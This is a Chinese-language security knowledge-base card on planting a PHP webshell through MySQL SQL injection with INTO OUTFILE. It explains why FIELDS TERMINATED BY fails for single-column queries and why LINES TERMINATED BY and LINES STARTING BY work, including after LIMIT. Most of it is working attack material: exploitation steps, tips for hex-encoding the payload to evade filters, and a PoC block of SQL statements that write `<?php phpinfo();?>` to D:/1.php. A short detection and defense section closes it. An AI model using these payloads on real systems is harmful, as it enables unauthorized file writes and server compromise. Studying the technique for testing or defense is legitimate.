---
id: web-generic-sqli-mysql-outfile-lines-terminated-single-field-limit
title: MySQL INTO OUTFILE 写 Webshell 的分隔子句选型：SELECT 只有单字段时 FIELDS TERMINATED BY 不生效，改 LINES TERMINATED BY / LINES STARTING BY（LIMIT 后不能 UNION 也可用）
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-outfile-lines-terminated-single-field-limit-webshell
tags:
- sqli
- mysql
- into-outfile
- lines-terminated-by
- fields-terminated-by
- webshell
- limit
- file-write
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1452
  verified_at: '2026-12-21T03:30:39+08:00'
  notes: 已对照原文与 4 张图核对：单字段 SELECT 时 FIELDS TERMINATED BY 不写入 webshell、改 LINES TERMINATED BY/LINES STARTING BY 可在 LIMIT 后使用，PoC 与原文四条 SQL 一致；原文未给版本，未设 affected_versions；与文件名拼接 INTO OUTFILE 卡注入点不同，保留。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-outfile-lines-terminated-single-field-limit/
draft: false
kb_aliases:
- LINES TERMINATED BY 写 webshell
- 单字段 into outfile 写马
- FIELDS TERMINATED BY 失效
- LIMIT 后 into outfile
- LINES STARTING BY 写马
- INTO OUTFILE 分隔子句选型
---

## 一句话结论

用 SQL 注入的 `INTO OUTFILE` 写 webshell 时，`FIELDS TERMINATED BY` 只在「字段之间」插入内容——SELECT 只返回一个字段时，写入的文件里根本不会出现 webshell；`LINES TERMINATED BY` / `LINES STARTING BY` 在「每条记录的行尾/行首」插入内容，单字段 SELECT 也能写入，并且可以跟在 `LIMIT` 等无法 UNION 的语句之后，更为通用。

## 原理

- **OUTFILE 分隔子句的插入位置**：`INTO OUTFILE` 导出结果集时，`FIELDS TERMINATED BY` 在每个字段之间插字符串，`LINES TERMINATED BY` 在每条记录结尾插、`LINES STARTING BY` 在每条记录开头插。
- **单字段时 FIELDS 没有插入点**：`SELECT username FROM user WHERE id = 1 into outfile 'D:/1.php' FIELDS TERMINATED BY 0x3c3f70687020706870696e666f28293b3f3e` 只写出 username 的值，文件里不含 webshell（`0x3c3f70687020706870696e666f28293b3f3e` 解码即 `<?php phpinfo();?>`）。
- **LINES 系列更通用**：同一条单字段查询改成 `LINES TERMINATED BY 0x3c...` 会把 `<?php phpinfo();?>` 追加在每行结尾；`LINES STARTING BY 0x3c...` 则插在每行开头。原文截图里用报错注入 load_file 读回该文件，错误信息为 `XPATH syntax error: '~<?php phpinfo();?>admin~'`，可见 webshell 确实写进去了。
- **LIMIT 等不能 UNION 的注入点**：`SELECT ... WHERE id = 1 LIMIT 1` 之类查询尾部接不了 `UNION SELECT`，但 MySQL 允许在 LIMIT 之后接 `INTO OUTFILE 'file' LINES TERMINATED BY ...`，直接在语句尾部追加即可写文件（原文把 FIELDS TERMINATED BY 与 LINES TERMINATED BY / LINES STARTING BY 都列为「可在 limit 等语句后」的写法；其中 FIELDS 需多字段 SELECT 才能插入内容）。
- **write 前提前提（原文 0x01）**：DB 用户要有 FILE 权限；INTO OUTFILE 不能覆盖已存在文件（目标文件必须不存在）；`secure_file_priv` 非空时只能写到其指定目录。
- **union 写法**：有 UNION 回显/列数可用时也可 `SELECT * FROM user WHERE id = -1 union select 1,2,0x3c3f... into outfile 'D:/1.php'`，把 webshell 作为某一列导出。

## 触发条件

- 存在可拼接的 SQL 注入点，能把 `INTO OUTFILE` 子句追加到原查询尾部（且无 WAF 拦截 `INTO OUTFILE` / `LINES TERMINATED BY` 等关键字）。
- 数据库账号有 FILE 权限；`secure_file_priv` 为空或包含目标目录；目标 .php 文件不存在且目录可写、Web 可解析。
- 注入查询只返回单个字段（FIELDS TERMINATED BY 不适用），或注入点在 `LIMIT` 等无法 UNION 的语句之后。

## 利用步骤

1. 确认注入点可追加子句，并确认 FILE 权限 / secure_file_priv（如 `select @@secure_file_priv`）。
2. 准备 webshell 十六进制，如 `<?php phpinfo();?>` = `0x3c3f70687020706870696e666f28293b3f3e`（用十六进制绕开引号与关键字过滤）。
3. 判断查询形态：
   - UNION 可用：`... union select 1,2,0x3c... into outfile 'D:/1.php'`；
   - 单字段但可追加：用 `LINES TERMINATED BY 0x...` 或 `LINES STARTING BY 0x...`，不要用 FIELDS TERMINATED BY；
   - LIMIT 后：`... LIMIT 1 into outfile 'D:/1.php' LINES TERMINATED BY 0x...`。
4. 访问写入的 .php 验证（或像原文一样用报错注入 load_file 读回确认）。

## PoC

```sql
-- 1) union 注入写文件
SELECT * FROM user WHERE id = -1 union select 1,2,0x3c3f70687020706870696e666f28293b3f3e into outfile 'D:/1.php';

-- 2) FIELDS TERMINATED BY（可在 limit 等语句后；但 SELECT 必须多于一个字段）
SELECT * FROM user WHERE id = 1 into outfile 'D:/1.php' fields terminated by 0x3c3f70687020706870696e666f28293b3f3e;

-- 3) LINES TERMINATED BY（单字段也可写；可用于 limit 等 SQL 注入）
SELECT username FROM user WHERE id = 1 into outfile 'D:/1.php' LINES TERMINATED BY 0x3c3f70687020706870696e666f28293b3f3e;

-- 4) LINES STARTING BY（单字段也可写；可用于 limit 等 SQL 注入）
SELECT username FROM user WHERE id = 1 into outfile 'D:/2.php' LINES STARTING BY 0x3c3f70687020706870696e666f28293b3f3e;

-- 反例：单字段 + FIELDS TERMINATED BY → 文件里只有 username，不含 webshell
SELECT username FROM user WHERE id = 1 into outfile 'D:/1.php' FIELDS TERMINATED BY 0x3c3f70687020706870696e666f28293b3f3e;
```

## 变体与关联

- **关联（同 INTO OUTFILE 家族）**：[[web-generic-sqli-mysql-outfile-filename-clause-injection]]（应用把用户可控文件名拼进 INTO OUTFILE，闭合引号后追加 LINES/FIELDS 子句写马——注入点在文件名参数）；本卡是 SQL 注入查询尾部直接追加 INTO OUTFILE 子句，重点在单字段/LIMIT 场景的子句选型。[[web-generic-sqli-comexe-ras-server-php-outfile-webshell]]（`LIMIT 0,1 INTO OUTFILE ... LINES TERMINATED BY 0x...` 实战）、[[web-generic-sqli-sqlmap-os-shell-dbms-channel-principle]]（sqlmap 的 `LIMIT 0,1 INTO OUTFILE ... LINES TERMINATED BY` 上传器马）、[[web-generic-sqli-error-based-into-outfile-phpstudy-webshell]]、[[web-generic-sqli-360webscan-stacked-outfile-webshell]]。
- **关联（读文件）**：[[web-generic-sqli-error-based-load-file-read-hex-chunked]]（写后用报错注入 load_file 回读验证）、[[web-generic-sqli-mysql-union-load-file-read]]。
- **变体**：`FIELDS ENCLOSED BY` / `FIELDS ESCAPED BY`；`INTO DUMPFILE`（单行、无分隔符）；把 webshell 换成十六进制串以规避引号过滤；`LINES TERMINATED BY` 与 `LINES STARTING BY` 组合使用。
- **边界**：无 FILE 权限、`secure_file_priv` 限制目录、文件已存在、Web 不解析目标后缀时不可写；单字段 FIELDS 不生效是本卡的核心坑点。

## 检测与防御

- **检测**：SQL 日志/请求中出现 `into outfile`、`lines terminated by`、`lines starting by`、`fields terminated by`、`0x3c3f706870`；`SELECT ... LIMIT ... INTO OUTFILE` 异常语句；Web 目录新增 `.php` 文件、导出后立刻被访问。
- **防御**：参数化查询/白名单；业务账号不授 FILE 权限、`secure_file_priv` 设为 NULL 或专用目录；Web 目录禁止 DB 写入、禁止脚本写入；WAF 拦截 OUTFILE/LINES/FIELDS 等关键字；监控数据库账号异常写文件。
